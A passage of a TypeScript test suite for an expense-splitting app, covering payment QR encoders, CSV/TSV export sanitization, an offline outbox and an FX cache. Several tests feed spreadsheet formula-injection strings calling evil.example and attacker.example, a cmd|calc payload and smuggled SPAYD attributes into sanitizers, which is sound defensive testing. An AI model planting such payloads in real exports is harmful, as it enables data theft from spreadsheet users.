        tripCurrency: 'EUR',
        amountMinor: 5000,
        cachedChfRate: 0,
      }).ok,
    ).toBe(false);
    expect(
      buildTwintPayHelper({
        twintPhone: ALLOW_TWINT_PHONE,
        tripCurrency: 'EUR',
        amountMinor: 5000,
        cachedChfRate: 1_000_000,
      }).ok,
    ).toBe(false);
  });
});

describe('Phase 1 — Formula-Safe CSV / Google Sheets TSV Exporter & Zero-PII Guarantees', () => {
  it('14. neutralizes Excel/Sheets formula injection prefixes including leading tabs, newlines, and control bytes', () => {
    expect(sanitizeSpreadsheetCell('=SUM(A1:A10)')).toBe("'=SUM(A1:A10)");
    expect(sanitizeSpreadsheetCell('\t=IMPORTXML("https://evil.example","//a")')).toBe(
      '\' =IMPORTXML("https://evil.example","//a")',
    );
    expect(sanitizeSpreadsheetCell('\r\n+cmd|\'/c calc\'!A0')).toBe("' +cmd|'/c calc'!A0");
    expect(sanitizeSpreadsheetCell('   -2+3')).toBe("'   -2+3");
    // P3-10: Plain negative numbers stay numeric in Excel/Sheets while formula expressions stay neutralized
    expect(sanitizeSpreadsheetCell('-12.50')).toBe('-12.50');
    expect(sanitizeSpreadsheetCell('-42')).toBe('-42');
    expect(sanitizeSpreadsheetCell('-12.50+1')).toBe("'-12.50+1");
    expect(sanitizeSpreadsheetCell('-A1')).toBe("'-A1");
    expect(sanitizeSpreadsheetCell('@HYPERLINK("https://evil.example")')).toBe(
      '\'@HYPERLINK("https://evil.example")',
    );
    expect(sanitizeSpreadsheetCell('|calc')).toBe("'|calc");
    expect(sanitizeSpreadsheetCell('%100')).toBe("'%100");
    expect(sanitizeSpreadsheetCell('\u0000=1+1')).toBe("'=1+1");
    expect(sanitizeSpreadsheetCell('Večera\tKoliba\r\nSobota')).toBe('Večera Koliba Sobota');
    expect(sanitizeSpreadsheetCell(null)).toBe('');
  });

  it('15. computes Solo vs Shared spending and excludes settlements and soft-deleted expenses from My Cost', () => {
    const members = [
      { id: 'm_adam', nickname: 'Adam' },
      { id: 'm_martin', nickname: 'Martin' },
    ];

    const sharedExp = makeSampleExpense({
      id: 'exp_shared',
      payerMemberId: 'm_adam',
      baseAmountMinor: 10000, // 100 EUR
      splitsBaseMinorUnits: { m_adam: 5000, m_martin: 5000 },
    });

    const soloExp = makeSampleExpense({
      id: 'exp_solo',
      description: 'Káva na svahu (Len ja)',
      payerMemberId: 'm_adam',
      originalAmountMinor: 450,
      baseAmountMinor: 450,
      splitInputs: { m_adam: 1 },
      splitsBaseMinorUnits: { m_adam: 450 },
    });

    const settlementExp = makeSampleExpense({
      id: 'exp_settle',
      type: 'settlement',
      description: 'Vyrovnanie',
      payerMemberId: 'm_martin',
      originalAmountMinor: 2000,
      baseAmountMinor: 2000,
      splitInputs: { m_adam: 2000 },
      splitsBaseMinorUnits: { m_adam: 2000 },
    });

    const deletedExp = makeSampleExpense({
      id: 'exp_deleted',
      payerMemberId: 'm_martin',
      baseAmountMinor: 99900,
      splitsBaseMinorUnits: { m_adam: 99900 },
      isDeleted: true,
    });

    expect(isSoloExpense(soloExp)).toBe(true);
    expect(isSoloExpense(sharedExp)).toBe(false);
    expect(isSoloExpense(settlementExp)).toBe(false);

    const balances = computeExportMemberBalances(members, [
      sharedExp,
      soloExp,
      settlementExp,
      deletedExp,
    ]);
    const adam = balances.find((b) => b.memberId === 'm_adam');
    const martin = balances.find((b) => b.memberId === 'm_martin');

    expect(adam).toMatchObject({
      paidSharedMinor: 10000,
      spentSharedMinor: 5000,
      spentSoloMinor: 450,
      totalMyCostMinor: 5450, // Shared (50.00) + Solo (4.50), excludes settlement!
      netBalanceMinor: 3000, // +50.00 owed - 20.00 settled = +30.00
    });
    expect(martin).toMatchObject({
      paidSharedMinor: 0,
      spentSharedMinor: 5000,
      spentSoloMinor: 0,
      totalMyCostMinor: 5000,
      netBalanceMinor: -3000, // -50.00 owed + 20.00 paid in settlement = -30.00
    });
  });

  it('16. exports UTF-8 BOM RFC-4180 CSV & tab-safe Google Sheets TSV with formula defense and zero PII leaks', () => {
    const maliciousExp = makeSampleExpense({
      id: 'exp_formula',
      description: '\t=IMPORTXML("https://attacker.example", "//secret"), "quoted"',
      payerMemberId: 'm_adam',
      baseAmountMinor: 6000,
      originalAmountMinor: 6000,
      splitsBaseMinorUnits: { m_adam: 3000, m_martin: 3000 },
      splitInputs: { m_adam: 1, m_martin: 1 },
    });

    const piiInNoteExp = makeSampleExpense({
      id: 'exp_pii_note',
      description: `Pay me at ${ALLOW_SK_VALID_1} or ${ALLOW_TWINT_PHONE} or ${ALLOW_TEST_EMAIL}`,
      payerMemberId: 'm_martin',
      baseAmountMinor: 1000,
      originalAmountMinor: 1000,
      splitInputs: { m_martin: 1 },
      splitsBaseMinorUnits: { m_martin: 1000 },
    });

    // Simulate an untyped caller sneaking extra PII fields onto objects at runtime
    const untypedInput = {
      trip: {
        name: 'Skitrip Jasná 2027',
        baseCurrency: 'EUR' as const,
        iban: ALLOW_SK_VALID_2,
      },
      members: [
        { id: 'm_adam', nickname: 'Adam', email: ALLOW_TEST_EMAIL },
        { id: 'm_martin', nickname: 'Martin', twintPhone: ALLOW_TWINT_PHONE },
      ],
      expenses: [maliciousExp, piiInNoteExp],
    };

    const csv = exportTripToCsv(untypedInput as unknown as Parameters<typeof exportTripToCsv>[0]);
    const tsv = exportTripToSheetsTsv(
      untypedInput as unknown as Parameters<typeof exportTripToSheetsTsv>[0],
    );

    // UTF-8 BOM + RFC-4180 CRLF & escaped double quotes in CSV
    expect(csv.startsWith('\uFEFF')).toBe(true);
    expect(csv).toContain('\r\n');
    expect(csv).toContain('\' =IMPORTXML(""https://attacker.example"", ""//secret""), ""quoted""');
    expect(csv).toContain('Share: Adam (EUR)');
    expect(csv).toContain('Balances Summary');

    // TSV has exact column alignment and neutralizes + RFC-quotes cells containing '"' so Sheets cannot strip quotes or execute
    const tsvLines = tsv.split('\n');
    const ledgerHeader = tsvLines[2]?.split('\t') ?? [];
    const firstExpenseRow = tsvLines[3]?.split('\t') ?? [];
    expect(firstExpenseRow.length).toBe(ledgerHeader.length);
    expect(firstExpenseRow[2]?.startsWith('"\' =IMPORTXML')).toBe(true);

    // Second expense is Solo ('Yes') and all PII (IBAN, +41 phone, email) was scrubbed & omitted
    const secondExpenseRow = tsvLines[4]?.split('\t') ?? [];
    expect(secondExpenseRow[9]).toBe('Yes');

    for (const exported of [csv, tsv]) {
      expect(exported).not.toContain(ALLOW_SK_VALID_1);
      expect(exported).not.toContain(ALLOW_SK_VALID_2);
      expect(exported).not.toContain(ALLOW_TWINT_PHONE);
      expect(exported).not.toContain(ALLOW_TEST_EMAIL);
    }
  });
});

describe('Phase 1 — Revision-Aware IndexedDB Outbox, FX Cache & Shared-PC Wipe', () => {
  beforeEach(async () => {
    await wipeAllLocalData();
  });

  it('17. coalesces multiple offline updates to the same server expense while preserving original baseRevision & baseSnapshot', async () => {
    const serverSnapshotRev2 = makeSampleExpense({
      id: 'exp_dinner',
      description: 'Večera v1',
      baseAmountMinor: 5000,
      originalAmountMinor: 5000,
      revision: 2,
    });

    const firstOfflineEdit = await enqueueOutboxMutation({
      tripId: 'trip_jasna',
      expenseId: 'exp_dinner',
      opType: 'update',
      baseRevision: 2,
      baseSnapshot: serverSnapshotRev2,
      proposedExpense: {
        ...serverSnapshotRev2,
        description: 'Večera v2 (pridané pivo)',
        baseAmountMinor: 6200,
        originalAmountMinor: 6200,
        revision: 3,
      },
      queuedAtIso: '2026-11-29T12:00:00.000Z',
    });

    expect(firstOfflineEdit).not.toBeNull();
    if (!firstOfflineEdit) return;

    // User edits the already-queued expense a second & third time offline
    const thirdOfflineEdit = await enqueueOutboxMutation({
      tripId: 'trip_jasna',
      expenseId: 'exp_dinner',
      opType: 'update',
      // Even if caller passed overlaid revision 3, Outbox must preserve original baseRevision 2!
      baseRevision: 3,
      baseSnapshot: firstOfflineEdit.proposedExpense,
      proposedExpense: {
        ...serverSnapshotRev2,
        description: 'Večera v3 (finálny účet)',
        baseAmountMinor: 7500,
        originalAmountMinor: 7500,
        revision: 99,
      },
      queuedAtIso: '2026-11-29T12:10:00.000Z',
    });

    const tripQueue = await getOutboxMutationsForTrip('trip_jasna');
    expect(tripQueue).toHaveLength(1);
    expect(thirdOfflineEdit?.opId).toBe(firstOfflineEdit?.opId);
    expect(tripQueue[0]).toMatchObject({
      opType: 'update',
      baseRevision: 2,
      baseSnapshot: { description: 'Večera v1', revision: 2 },
      proposedExpense: {
        description: 'Večera v3 (finálny účet)',
        baseAmountMinor: 7500,
        revision: 3, // Strictly baseRevision + 1
      },
    });
  });

  it('18. coalesces offline create + offline update into a single create at revision 1', async () => {
    const draft = makeSampleExpense({
      id: 'exp_offline_new',
      description: 'Diaľničná známka',
      revision: 1,
    });

    await enqueueOutboxMutation({
      tripId: 'trip_jasna',
      expenseId: 'exp_offline_new',
      opType: 'create',
      baseRevision: 0,
      baseSnapshot: null,
      proposedExpense: draft,
    });

    const updatedCreate = await enqueueOutboxMutation({
      tripId: 'trip_jasna',
      expenseId: 'exp_offline_new',
      opType: 'update',
      baseRevision: 1,
      baseSnapshot: draft,
      proposedExpense: {
        ...draft,
        description: 'Diaľničná známka SK + AT',
        baseAmountMinor: 2150,
        originalAmountMinor: 2150,
      },
    });

    const queue = await getOutboxMutationsForTrip('trip_jasna');
    expect(queue).toHaveLength(1);
    expect(updatedCreate).toMatchObject({
      opType: 'create',
      baseRevision: 0,
      baseSnapshot: null,
      proposedExpense: {
        description: 'Diaľničná známka SK + AT',
        baseAmountMinor: 2150,
        revision: 1,
      },
    });
  });

  it('19. cancels offline create + offline soft-delete before first sync so zero server write occurs', async () => {
    const draft = makeSampleExpense({ id: 'exp_ephemeral', revision: 1 });

    const created = await enqueueOutboxMutation({
      tripId: 'trip_jasna',
      expenseId: 'exp_ephemeral',
      opType: 'create',
      baseRevision: 0,
      baseSnapshot: null,
      proposedExpense: draft,
    });
    expect(created).not.toBeNull();

    const cancelled = await enqueueOutboxMutation({
      tripId: 'trip_jasna',
      expenseId: 'exp_ephemeral',
      opType: 'soft-delete',
      baseRevision: 1,
      baseSnapshot: draft,
      proposedExpense: { ...draft, isDeleted: true },
    });

    expect(cancelled).toBeNull();
    expect(await getOutboxMutationsForTrip('trip_jasna')).toEqual([]);
  });

  it('20. coalesces server-backed update + soft-delete + restore while keeping baseRevision intact', async () => {
    const serverExp = makeSampleExpense({ id: 'exp_toggle', revision: 4, isDeleted: false });

    await enqueueOutboxMutation({
      tripId: 'trip_jasna',
      expenseId: 'exp_toggle',
      opType: 'update',
      baseRevision: 4,
      baseSnapshot: serverExp,
      proposedExpense: { ...serverExp, description: 'Edited offline' },
    });

    const afterDelete = await enqueueOutboxMutation({
      tripId: 'trip_jasna',
      expenseId: 'exp_toggle',
      opType: 'soft-delete',
      baseRevision: 5,
      baseSnapshot: serverExp,
      proposedExpense: { ...serverExp, description: 'Edited offline', isDeleted: true },
    });
    expect(afterDelete?.opType).toBe('soft-delete');
    expect(afterDelete?.proposedExpense.isDeleted).toBe(true);
    expect(afterDelete?.baseRevision).toBe(4);

    const afterRestore = await enqueueOutboxMutation({
      tripId: 'trip_jasna',
      expenseId: 'exp_toggle',
      opType: 'restore',
      baseRevision: 5,
      baseSnapshot: serverExp,
      proposedExpense: { ...serverExp, description: 'Edited offline', isDeleted: false },
    });
    expect(afterRestore?.opType).toBe('update');
    expect(afterRestore?.proposedExpense.isDeleted).toBe(false);
    expect(afterRestore?.baseRevision).toBe(4);
    expect(afterRestore?.proposedExpense.revision).toBe(5);
  });

  it('21. overlays queued creates, updates, and soft-deletes onto serverExpenses via applyOutboxOverlay', async () => {
    const exp1 = makeSampleExpense({ id: 'exp_1', description: 'Server v1', revision: 1 });
    const exp2 = makeSampleExpense({ id: 'exp_2', description: 'To delete', revision: 2 });
    const exp3Offline = makeSampleExpense({ id: 'exp_3', description: 'Created offline', revision: 1 });

    await enqueueOutboxMutation({
      tripId: 'trip_jasna',
      expenseId: 'exp_1',
      opType: 'update',
      baseRevision: 1,
      baseSnapshot: exp1,
      proposedExpense: { ...exp1, description: 'Local v2' },
      queuedAtIso: '2026-11-29T13:00:00.000Z',
    });

    await enqueueOutboxMutation({
      tripId: 'trip_jasna',
      expenseId: 'exp_2',
      opType: 'soft-delete',
      baseRevision: 2,
      baseSnapshot: exp2,
      proposedExpense: { ...exp2, isDeleted: true },
      queuedAtIso: '2026-11-29T13:01:00.000Z',
    });

    await enqueueOutboxMutation({
      tripId: 'trip_jasna',
      expenseId: 'exp_3',
      opType: 'create',
      baseRevision: 0,
      baseSnapshot: null,
      proposedExpense: exp3Offline,
      queuedAtIso: '2026-11-29T13:02:00.000Z',
    });

    const mutations = await getOutboxMutationsForTrip('trip_jasna');
    const overlaid = applyOutboxOverlay([exp1, exp2], mutations);

    expect(overlaid).toHaveLength(3);
    expect(overlaid.find((e) => e.id === 'exp_1')?.description).toBe('Local v2');
    expect(overlaid.find((e) => e.id === 'exp_2')?.isDeleted).toBe(true);
    expect(overlaid.find((e) => e.id === 'exp_3')?.description).toBe('Created offline');
  });

  it('22. transitions through syncing -> conflict and resolves via keep-mine, merge, and keep-server', async () => {
    const baseRev2 = makeSampleExpense({ id: 'exp_race', description: 'Original', revision: 2 });
    const mineOffline = { ...baseRev2, description: 'Adam Offline Edit', baseAmountMinor: 8000 };
    const serverRev3 = {
      ...baseRev2,
      description: 'Martin Concurrent Edit',
      baseAmountMinor: 9000,
      revision: 3,
    };

    const queued = await enqueueOutboxMutation({
      opId: 'op_race_1',
      tripId: 'trip_jasna',
      expenseId: 'exp_race',
      opType: 'update',
      baseRevision: 2,
      baseSnapshot: baseRev2,
      proposedExpense: mineOffline,
    });
    expect(queued?.status).toBe('queued');

    const syncing = await markOutboxSyncing('op_race_1');
    expect(syncing.status).toBe('syncing');

    const conflicted = await markOutboxConflict('op_race_1', serverRev3);
    expect(conflicted.status).toBe('conflict');
    expect(conflicted.serverConflictSnapshot?.revision).toBe(3);

    // While unresolved in conflict, applyOutboxOverlay exposes authoritative server state
    const duringConflict = applyOutboxOverlay([baseRev2], [conflicted]);
    expect(duringConflict[0]?.description).toBe('Martin Concurrent Edit');

    // Resolution A: keep-mine rebases onto revision 3 -> proposed revision 4
    const keptMine = await resolveOutboxConflict('op_race_1', 'keep-mine');
    expect(keptMine).toMatchObject({
      status: 'queued',
      baseRevision: 3,
      proposedExpense: {
        description: 'Adam Offline Edit',
        revision: 4,
      },
    });
    expect(keptMine?.serverConflictSnapshot).toBeUndefined();

    // Conflict again at revision 5, then resolve via 'merge'
    const serverRev5 = { ...serverRev3, revision: 5 };
    await markOutboxConflict('op_race_1', serverRev5);
    const mergedPayload = {
      ...serverRev5,
      description: 'Merged Adam + Martin',
      baseAmountMinor: 8500,
    };
    const merged = await resolveOutboxConflict('op_race_1', 'merge', mergedPayload);
    expect(merged).toMatchObject({
      status: 'queued',
      baseRevision: 5,
      proposedExpense: {
        description: 'Merged Adam + Martin',
        baseAmountMinor: 8500,
        revision: 6,
      },
    });

    // Conflict a third time, then resolve via 'keep-server' -> deletes Outbox item
    await markOutboxConflict('op_race_1', { ...serverRev5, revision: 7 });
    const keptServer = await resolveOutboxConflict('op_race_1', 'keep-server');
    expect(keptServer).toBeNull();
    expect(await getOutboxMutation('op_race_1')).toBeNull();
  });

  it('23. removes synced Outbox mutations via removeOutboxMutation and rejects invalid non-create baseRevision', async () => {
    const base = makeSampleExpense({ id: 'exp_rm', revision: 1 });
    const item = await enqueueOutboxMutation({
      opId: 'op_rm_1',
      tripId: 'trip_jasna',
      expenseId: 'exp_rm',
      opType: 'update',
      baseRevision: 1,
      baseSnapshot: base,
      proposedExpense: { ...base, description: 'Updated' },
    });
    expect(item?.opId).toBe('op_rm_1');

    await removeOutboxMutation('op_rm_1');
    expect(await getOutboxMutationsForTrip('trip_jasna')).toEqual([]);

    await expect(
      enqueueOutboxMutation({
        tripId: 'trip_jasna',
        expenseId: 'exp_bad_rev',
        opType: 'update',
        baseRevision: 0,
        baseSnapshot: base,
        proposedExpense: base,
      }),
    ).rejects.toThrow(/baseRevision/);
  });

  it('24. caches historical FX rates, retrieves exact date & latest pair fallback, and enforces 0 < rate < 1e6', async () => {
    await cacheFxRate({
      fromCurrency: 'EUR',
      toCurrency: 'CHF',
      rateDate: '2026-11-25',
      rate: 0.931,
    });
    await cacheFxRate({
      fromCurrency: 'EUR',
      toCurrency: 'CHF',
      rateDate: '2026-11-28',
      rate: 0.942,
    });

    const exact = await getCachedFxRate('EUR', 'CHF', '2026-11-25');
    expect(exact?.rate).toBe(0.931);

    const latestFallback = await getCachedFxRate('EUR', 'CHF');
    expect(latestFallback?.rateDate).toBe('2026-11-28');
    expect(latestFallback?.rate).toBe(0.942);

    const sameCurrency = await getCachedFxRate('EUR', 'EUR', '2026-11-29');
    expect(sameCurrency?.rate).toBe(1);

    expect(await getCachedFxRate('PLN', 'EUR', '2026-11-29')).toBeNull();

    for (const invalidRate of [0, -1.05, 1_000_000, Number.NaN, Number.POSITIVE_INFINITY]) {
      await expect(
        cacheFxRate({
          fromCurrency: 'EUR',
          toCurrency: 'CZK',
          rateDate: '2026-11-29',
          rate: invalidRate,
        }),
      ).rejects.toThrow(/sanity check/);
    }
  });

  it('25. wipeAllLocalData() clears Outbox DB, FX Cache DB, and rm_* storage keys while allowing clean reopen', async () => {
    window.localStorage.setItem('rm_locale', 'cs');
    window.localStorage.setItem('rm_theme', 'dark');
    window.localStorage.setItem('unrelated_app_key', 'keep_me');
    window.sessionStorage.setItem('pendingExpenseId', 'exp_deep_link');

    const draft = makeSampleExpense({ id: 'exp_wipe', revision: 1 });
    await enqueueOutboxMutation({
      tripId: 'trip_jasna',
      expenseId: 'exp_wipe',
      opType: 'create',
      baseRevision: 0,
      baseSnapshot: null,
      proposedExpense: draft,
    });
    await cacheFxRate({
      fromCurrency: 'PLN',
      toCurrency: 'EUR',
      rateDate: '2026-11-29',
      rate: 0.232,
    });

    await wipeAllLocalData();

    expect(window.localStorage.getItem('rm_locale')).toBeNull();
    expect(window.localStorage.getItem('rm_theme')).toBeNull();
    expect(window.localStorage.getItem('unrelated_app_key')).toBe('keep_me');
    expect(window.sessionStorage.getItem('pendingExpenseId')).toBeNull();

    expect(await getOutboxMutationsForTrip('trip_jasna')).toEqual([]);
    expect(await getCachedFxRate('PLN', 'EUR', '2026-11-29')).toBeNull();

    // Ensure connections cleanly reopen after wipe without blocked/closed-handle errors
    const afterWipe = await enqueueOutboxMutation({
      tripId: 'trip_jasna',
      expenseId: 'exp_after_wipe',
      opType: 'create',
      baseRevision: 0,
      baseSnapshot: null,
      proposedExpense: { ...draft, id: 'exp_after_wipe' },
    });
    expect(afterWipe?.expenseId).toBe('exp_after_wipe');
  });

  it('26. passes the repository PII & secret hygiene scanner across all Phase 1 payments, export, storage, and test files', () => {
    const ownedFiles = [
      'src/domain/payments/validators.ts',
      'src/domain/payments/encoders.ts',
      'src/domain/payments/index.ts',
      'src/domain/export/exporter.ts',
      'src/domain/export/index.ts',
      'src/storage/outbox.ts',
      'src/storage/fxCache.ts',
      'src/storage/index.ts',
      'src/__tests__/paymentsExportOutbox.test.ts',
    ];

    for (const relPath of ownedFiles) {
      const content = readFileSync(resolve(process.cwd(), relPath), 'utf8');
      expect(scanTextForPiiOrSecrets(content, relPath)).toEqual([]);
    }
  });

  it('27. rejects empty or whitespace-only payloads in renderQrSvg', async () => {
    await expect(renderQrSvg('')).rejects.toThrow(/empty payload/i);
    await expect(renderQrSvg('   \n\t  ')).rejects.toThrow(/empty payload/i);
  });

  it('28. enforces EPC SEPA maximum amount cap and rejects invalid BICs even on EEA IBANs', () => {
    expect(
      encodeSepaEpcQr({
        iban: ALLOW_DE_IBAN,
        bic: 'INVALID_BIC',
        amountMinor: 1000,
        currency: 'EUR',
        holderName: 'Anna Müller',
      }).ok,
    ).toBe(false);

    expect(
      encodeSepaEpcQr({
        iban: ALLOW_AT_IBAN,
        amountMinor: 100_000_000_000, // Exceeds 999,999,999.99 EUR EPC limit
        currency: 'EUR',
        holderName: 'Stefan Gruber',
      }).ok,
    ).toBe(false);
  });

  it('29. formats 0-decimal HUF trips without fractional decimals in CSV & Google Sheets TSV exports', () => {
    const hufExp = makeSampleExpense({
      id: 'exp_budapest',
      description: 'Lángos & Termály',
      payerMemberId: 'm_adam',
      originalAmountMinor: 18000,
      originalCurrency: 'HUF',
      baseAmountMinor: 18000,
      splitInputs: { m_adam: 1, m_martin: 1 },
      splitsBaseMinorUnits: { m_adam: 9000, m_martin: 9000 },
    });

    const tsv = exportTripToSheetsTsv({
      trip: { name: 'Budapest Weekend', baseCurrency: 'HUF' },
      members: [
        { id: 'm_adam', nickname: 'Adam' },
        { id: 'm_martin', nickname: 'Martin' },
      ],
      expenses: [hufExp],
    });

    expect(tsv).toContain('18000\tHUF\t1\t18000');
    expect(tsv).toContain('Adam\t18000\t9000\t0\t9000\t9000');
    expect(tsv).toContain('Martin\t0\t9000\t0\t9000\t-9000');
  });

  it('30. guards resolveOutboxConflict against missing opId, missing conflict snapshot, or missing merge payload', async () => {
    await expect(resolveOutboxConflict('op_nonexistent', 'keep-mine')).rejects.toThrow(/not found/);

    const base = makeSampleExpense({ id: 'exp_guard', revision: 1 });
    await enqueueOutboxMutation({
      opId: 'op_not_conflicted',
      tripId: 'trip_jasna',
      expenseId: 'exp_guard',
      opType: 'update',
      baseRevision: 1,
      baseSnapshot: base,
      proposedExpense: { ...base, description: 'Queued only' },
    });

    await expect(resolveOutboxConflict('op_not_conflicted', 'keep-mine')).rejects.toThrow(
      /no serverConflictSnapshot/,
    );

    await markOutboxConflict('op_not_conflicted', { ...base, revision: 2 });
    await expect(resolveOutboxConflict('op_not_conflicted', 'merge')).rejects.toThrow(
      /mergedExpense/,
    );
  });

  it('31. hardens quoted TSV formula bypasses, Unicode line breaks, ReDoS, SPAYD %, bidi controls, TWINT overflow, and Outbox conflict guards', async () => {
    // 1. Quoted TSV formula bypass + Unicode LS/PS + fullwidth operators + bidi controls
    expect(sanitizeSpreadsheetCell('"=IMPORTDATA(\\"https://evil.example\\")"')).toMatch(/^'"=/);
    expect(sanitizeSpreadsheetCell('\u200B\u202E\uFF1D1+1')).toBe("'\uFF1D1+1");
    expect(sanitizeSpreadsheetCell('Lunch\u2028=IMPORTXML("https://evil.example","//a")')).toBe(
      'Lunch =IMPORTXML("https://evil.example","//a")',
    );

    const quotedFormulaExp = makeSampleExpense({
      id: 'exp_quoted_tsv',
      description: '"=IMPORTDATA(\\"https://evil.example\\")"',
    });
    const tsv = exportTripToSheetsTsv({
      trip: { name: 'TSV Safety', baseCurrency: 'EUR' },
      members: [
        { id: 'm_adam', nickname: 'Adam' },
        { id: 'm_martin', nickname: 'Martin' },
        { id: 'm_michal', nickname: 'Michal' },
      ],
      expenses: [quotedFormulaExp],
    });
    const tsvDataRow = tsv.split('\n')[3]?.split('\t') ?? [];
    // Unquoting outer TSV quotes must still start with "'" so Sheets never evaluates `=IMPORTDATA`
    const unquotedDesc = (tsvDataRow[2] ?? '').replace(/^"|"$/g, '').replace(/""/g, '"');
    expect(unquotedDesc.startsWith("'")).toBe(true);

    // 2. Linear-time O(N) email PII scrub check (< 100ms on pathological 20KB input)
    const startMs = performance.now();
    const pathological = `a@${'a.'.repeat(10_000)}1`;
    expect(scanTextForPiiOrSecrets(pathological, 'redos-check')).toEqual([]);
    expect(performance.now() - startMs).toBeLessThan(150);

    // 3. SPAYD `%` stripping (`%2A` attribute injection & raw `%` bank decode safety) + EPC bidi stripping + QR data URL
    const spaydPct = encodeCzechSpayd({
      iban: ALLOW_CZ_IBAN,
      amountMinor: 5000,
      currency: 'CZK',
      holderName: 'Jan%2AACC:EVIL',
      note: 'Zľava 50% %2AAM:999999.00',
    });
    expect(spaydPct.ok).toBe(true);
    if (spaydPct.ok) {
      expect(spaydPct.payload).not.toContain('%');
      const dataUrl = await renderQrSvgDataUrl(spaydPct.payload);
      expect(dataUrl.startsWith('data:image/svg+xml;utf8,')).toBe(true);
    }

    const epcBidi = encodeSepaEpcQr({
      iban: ALLOW_DE_IBAN,
      amountMinor: 1500,
      currency: 'EUR',
      holderName: 'Anna\u202EMüller',
      note: 'Ref\u200B123',
    });
    expect(epcBidi.ok).toBe(true);
    if (epcBidi.ok) {
      expect(epcBidi.payload).not.toContain('\u202E');
      expect(epcBidi.payload).not.toContain('\u200B');
    }

    // 4. TWINT overflow check beyond MAX_PAYMENT_MINOR_UNITS
    expect(
      buildTwintPayHelper({
        twintPhone: ALLOW_TWINT_PHONE,
        tripCurrency: 'EUR',
        amountMinor: 1_000_000_000,
        cachedChfRate: 500_000,
      }).ok,
    ).toBe(false);

    // 5. Outbox rejects duplicate enqueues while 'syncing' or 'conflict', and ignores stale serverConflictSnapshot
    const serverRev3 = makeSampleExpense({ id: 'exp_lock', description: 'Rev 3', revision: 3 });
    const queued = await enqueueOutboxMutation({
      opId: 'op_lock_1',
      tripId: 'trip_jasna',
      expenseId: 'exp_lock',
      opType: 'update',
      baseRevision: 3,
      baseSnapshot: serverRev3,
      proposedExpense: { ...serverRev3, description: 'Offline Edit' },
    });
    expect(queued).not.toBeNull();

    await markOutboxSyncing('op_lock_1');
    await expect(
      enqueueOutboxMutation({
        tripId: 'trip_jasna',
        expenseId: 'exp_lock',
        opType: 'update',
        baseRevision: 3,
        baseSnapshot: serverRev3,
        proposedExpense: { ...serverRev3, description: 'While Syncing' },
      }),
    ).rejects.toThrow(/sync transaction is in flight/);

    const conflictedAt4 = await markOutboxConflict('op_lock_1', {
      ...serverRev3,
      description: 'Server Rev 4',
      revision: 4,
    });
    await expect(
      enqueueOutboxMutation({
        tripId: 'trip_jasna',
        expenseId: 'exp_lock',
        opType: 'update',
        baseRevision: 4,
        baseSnapshot: serverRev3,
        proposedExpense: { ...serverRev3, description: 'While Conflicted' },
      }),
    ).rejects.toThrow(/unresolved conflict/);

    // Newer server revision 6 must NOT be overwritten by stale serverConflictSnapshot at revision 4
    const serverRev6 = { ...serverRev3, description: 'Server Rev 6', revision: 6 };
    const overlaidNewer = applyOutboxOverlay([serverRev6], [conflictedAt4]);
    expect(overlaidNewer[0]?.revision).toBe(6);
    expect(overlaidNewer[0]?.description).toBe('Server Rev 6');
  });
});
